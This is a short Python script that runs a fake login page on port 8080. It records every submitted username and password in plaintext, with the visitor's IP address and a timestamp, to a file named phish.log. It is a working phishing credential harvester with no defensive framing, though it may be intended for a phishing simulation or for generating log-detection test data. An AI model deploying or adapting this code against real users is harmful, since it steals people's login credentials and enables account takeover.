import http.server
import socketserver
import urllib.parse
from datetime import datetime

PORT = 8080
LOG_PATH = "/var/log/phish.log"

class Handler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/":
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.end_headers()
            self.wfile.write(b"""<html><body><h2>Login</h2>
                <form method='POST' action='/login'>
                <input name='username' placeholder='user'/>
                <input name='password' type='password' placeholder='password'/>
                <button type='submit'>Sign in</button>
                </form></body></html>""")
        else:
            self.send_error(404)

    def do_POST(self):
        if self.path == "/login":
            length = int(self.headers.get('Content-Length', 0))
            data = self.rfile.read(length).decode('utf-8')
            fields = urllib.parse.parse_qs(data)
            username = fields.get('username', [''])[0]
            password = fields.get('password', [''])[0]
            client_ip = self.client_address[0]
            ts = datetime.utcnow().isoformat() + "Z"
            line = f"{ts} phishing_login user={username} pass={password} src_ip={client_ip}\n"
            with open(LOG_PATH, "a", encoding="utf-8") as f:
                f.write(line)
            self.send_response(302)
            self.send_header("Location", "/")
            self.end_headers()
        else:
            self.send_error(404)

if __name__ == "__main__":
    with socketserver.TCPServer(("", PORT), Handler) as httpd:
        httpd.serve_forever()


